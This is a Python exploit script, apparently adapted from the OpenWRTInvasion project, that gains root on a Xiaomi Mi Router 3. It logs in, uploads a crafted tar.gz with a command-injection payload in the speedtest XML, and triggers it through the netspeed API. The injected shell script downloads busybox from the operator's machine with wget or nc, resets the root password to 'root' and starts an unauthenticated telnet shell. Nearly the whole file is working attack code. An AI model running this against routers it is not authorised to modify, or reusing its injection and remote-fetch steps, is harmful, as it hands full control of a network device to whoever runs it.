#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Xiaomi Mi Router 3 (R3) - open telnet via c_upload / netspeed command injection.
Pure stdlib. Payload preferred from external payload.tar.gz (GNU tar, ustar).
"""
import hashlib
import io
import json
import os
import random
import re
import socket
import subprocess
import sys
import tarfile
import threading
import time
import urllib.parse
import urllib.request
import getpass

BASE = os.path.dirname(os.path.abspath(__file__))
ROUTER = "192.168.31.1"
TOOLS = os.path.join(BASE, "mi-r3", "invasion", "OpenWRTInvasion-master", "script_tools")
STOK_FILE = os.path.join(BASE, ".stok")
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"

SCRIPT_SH = r"""#!/bin/ash
L=/tmp/invade.log
H="$REMOTE_ADDR"
P="$QUERY_STRING"
echo "== invade start H=$H P=$P date=$(date) ==" > $L
id >> $L 2>&1
uname -a >> $L 2>&1
cd /tmp
rm -f /tmp/busybox
wget -q -O /tmp/busybox "http://$H:$P/busybox-mipsel" >> $L 2>&1
echo "wget_rc=$?" >> $L
ls -l /tmp/busybox >> $L 2>&1
if [ ! -s /tmp/busybox ]; then
  echo "busybox-mipsel" | nc $H $P > /tmp/busybox 2>>$L
  echo "nc_rc=$?" >> $L
fi
chmod +x /tmp/busybox >> $L 2>&1
printf 'root\nroot\n' | passwd root >> $L 2>&1
echo "passwd_rc=$?" >> $L
/tmp/busybox telnetd -l /bin/sh >> $L 2>&1
echo "telnetd_sh_rc=$?" >> $L
sleep 1
if ! netstat -ln 2>/dev/null | grep -q ':23 '; then
  /tmp/busybox telnetd >> $L 2>&1
  echo "telnetd_plain_rc=$?" >> $L
fi
sleep 1
netstat -ln 2>/dev/null | grep ':23 ' >> $L 2>&1
echo "== invade end ==" >> $L
"""

XML_TMPL = """<?xml version="1.0"?>
<root>
\t<class type="1">
\t\t<item url="http://dl.ijinshan.com/safe/speedtest/FDFD1EF75569104A8DB823E08D06C21C.dat"/>
\t\t<item url="http://dl.ijinshan.com/safe/speedtest/FDFD1EF75569104A8DB823E08D06C21C.dat"/>
\t</class>
\t<class type="2">
\t\t<item url="http://%s -q -O /dev/null;%s;exit;wget http://%s "/>
\t</class>
\t<class type="3">
\t\t<item uploadurl="http://www.qq.com/"/>
\t</class>
</root>
"""

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def http_get(url, timeout=10):
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    with OPENER.open(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace")


def http_post(url, data, headers=None, timeout=15):
    h = {"User-Agent": UA, "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"}
    if headers:
        h.update(headers)
    req = urllib.request.Request(url, data=data, headers=h, method="POST")
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return "HTTP%d %s" % (e.code, e.read().decode("utf-8", "replace")[:300])
    except Exception as e:
        return "ERR %r" % (e,)


class DualServer(threading.Thread):
    """Serves script_tools over one port, speaking both raw-tcp (busybox nc) and HTTP (wget)."""

    def __init__(self, root, port):
        super().__init__(daemon=True)
        self.root = root
        self.port = port
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("0.0.0.0", port))
        self.sock.listen(16)
        self.log = []

    def run(self):
        while True:
            try:
                c, addr = self.sock.accept()
            except OSError:
                return
            threading.Thread(target=self.handle, args=(c, addr), daemon=True).start()

    def handle(self, c, addr):
        try:
            c.settimeout(10)
            head = b""
            while b"\n" not in head and len(head) < 512:
                chunk = c.recv(256)
                if not chunk:
                    return
                head += chunk
            line = head.split(b"\n")[0].strip()
            if line.upper().startswith(b"GET "):
                name = os.path.basename(line.split(b" ")[1].decode("utf-8", "replace").split("?")[0])
                body = b""
                fp = os.path.join(self.root, name)
                if os.path.exists(fp):
                    body = open(fp, "rb").read()
                self.log.append("HTTP  %-24s -> %d bytes" % (name, len(body)))
                hdr = ("HTTP/1.0 200 OK\r\nContent-Length: %d\r\nConnection: close\r\n\r\n" % len(body)).encode()
                c.sendall(hdr + body)
            else:
                name = os.path.basename(line.decode("utf-8", "replace").strip())
                body = b""
                fp = os.path.join(self.root, name)
                if os.path.exists(fp):
                    body = open(fp, "rb").read()
                self.log.append("RAW   %-24s -> %d bytes" % (name, len(body)))
                c.sendall(body)
        except Exception as e:
            self.log.append("ERR %r" % (e,))
        finally:
            try:
                c.close()
            except Exception:
                pass


def build_payload(command, router, fmt=tarfile.USTAR_FORMAT):
    xml = XML_TMPL % (router, command, router)
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz", format=fmt) as tar:
        for name, data, mode in (("script.sh", SCRIPT_SH.encode(), 0o755),
                                 ("speedtest_urls.xml", xml.encode(), 0o644)):
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            ti.mode = mode
            ti.mtime = int(time.time())
            ti.uid = ti.gid = 0
            ti.uname = ti.gname = ""
            tar.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def build_with_gnu_tar(command, router):
    work = os.path.join(BASE, "build")
    os.makedirs(work, exist_ok=True)
    open(os.path.join(work, "script.sh"), "wb").write(SCRIPT_SH.encode())
    open(os.path.join(work, "speedtest_urls.xml"), "w", encoding="utf-8", newline="\n").write(
        XML_TMPL % (router, command, router))
    out = os.path.join(BASE, "payload_gnu.tar.gz")
    if os.path.exists(out):
        os.remove(out)
    subprocess.run(["tar", "--format=ustar", "-czf", out, "-C", work, "script.sh", "speedtest_urls.xml"],
                   check=True)
    return open(out, "rb").read()


def login(router):
    html = http_get("http://%s/cgi-bin/luci/web" % router)
    mac = re.findall(r"deviceId = '([^']+)'", html)
    key = re.findall(r"key: '([^']+)'", html)
    if not mac or not key:
        print("    !! cannot parse deviceId/key")
        return None
    mac, key = mac[0], key[0]
    pw = getpass.getpass("    router admin password (hidden): ")
    nonce = "0_%s_%d_%d" % (mac, int(time.time()), random.randint(1000, 9999))
    account = hashlib.sha1((pw + key).encode()).hexdigest()
    hashed = hashlib.sha1((nonce + account).encode()).hexdigest()
    body = urllib.parse.urlencode({"username": "admin", "password": hashed,
                                   "logtype": "2", "nonce": nonce}).encode()
    resp = http_post("http://%s/cgi-bin/luci/api/xqsystem/login" % router, body)
    tok = re.findall(r'"token":"(.*?)"', resp)
    if not tok:
        print("    login resp: %s" % resp[:200])
        return None
    return tok[0]


def stok_alive(router, stok):
    try:
        r = http_get("http://%s/cgi-bin/luci/;stok=%s/api/misystem/sys_info" % (router, stok))
    except Exception:
        return False
    return '"code":401' not in r and "Invalid token" not in r


def upload(router, stok, payload):
    boundary = "----WebKitFormBoundary" + hashlib.md5(str(time.time()).encode()).hexdigest()
    pre = ("--%s\r\nContent-Disposition: form-data; name=\"image\"; filename=\"payload.tar.gz\"\r\n"
           "Content-Type: application/x-gzip\r\n\r\n" % boundary).encode()
    post = ("\r\n--%s--\r\n" % boundary).encode()
    return http_post("http://%s/cgi-bin/luci/;stok=%s/api/misystem/c_upload" % (router, stok),
                     pre + payload + post,
                     {"Content-Type": "multipart/form-data; boundary=%s" % boundary},
                     timeout=40)


def main():
    router, port = ROUTER, 8000
    a = sys.argv[1:]
    if "--ip" in a:
        router = a[a.index("--ip") + 1]
    if "--port" in a:
        port = int(a[a.index("--port") + 1])

    stok = None
    if os.path.exists(STOK_FILE):
        cand = open(STOK_FILE).read().strip()
        print("[0/6] reusing saved stok %s..." % cand[:10])
        if stok_alive(router, cand):
            stok = cand
            print("      still valid")
        else:
            print("      expired, will login again")
    if not stok:
        print("[1/6] login:")
        stok = login(router)
        if not stok:
            print("    !! login failed")
            sys.exit(1)
        open(STOK_FILE, "w").write(stok)
    print("      stok=%s..." % stok[:12])

    print("[2/6] starting file server on 0.0.0.0:%d" % port)
    srv = DualServer(TOOLS, port)
    srv.start()

    cmd = "((sh /tmp/script.sh) &)"
    candidates = []
    ext = os.path.join(BASE, "payload.tar.gz")
    if os.path.exists(ext):
        candidates.append(("payload.tar.gz (prebuilt)", open(ext, "rb").read()))
    try:
        candidates.append(("GNU tar (built now)", build_with_gnu_tar(cmd, router)))
    except Exception as e:
        print("      gnu tar build failed: %r" % (e,))
    candidates.append(("python tarfile ustar", build_payload(cmd, router, tarfile.USTAR_FORMAT)))
    candidates.append(("python tarfile gnu", build_payload(cmd, router, tarfile.GNU_FORMAT)))

    print("[3/6] uploading payload (%d variants)" % len(candidates))
    ok_upload = False
    for label, data in candidates:
        resp = upload(router, stok, data)
        try:
            code = json.loads(resp).get("code")
        except Exception:
            code = None
        print("      %-24s %5d B -> %s" % (label, len(data), resp[:110]))
        if code == 0:
            ok_upload = True
            print("      uploaded OK")
            break

    print("[4/6] triggering command injection")
    trg = http_get("http://%s/cgi-bin/luci/;stok=%s/api/xqnetdetect/netspeed?%d" % (router, stok, port),
                   timeout=60)
    print("      netspeed -> %s" % trg[:160])

    print("[5/6] waiting for telnetd on %s:23" % router)
    ok = False
    for _ in range(25):
        time.sleep(1)
        try:
            s = socket.create_connection((router, 23), timeout=2)
            s.close()
            ok = True
            break
        except OSError:
            sys.stdout.write(".")
            sys.stdout.flush()
    print()

    print("[6/6] server log")
    for line in srv.log:
        print("      [srv] %s" % line)

    if ok:
        print("\nRESULT: OK - telnet port 23 is OPEN")
        print("        next: python telnet_shell.py")
    else:
        print("\nRESULT: FAILED - port 23 closed (upload_ok=%s)" % ok_upload)


if __name__ == "__main__":
    main()
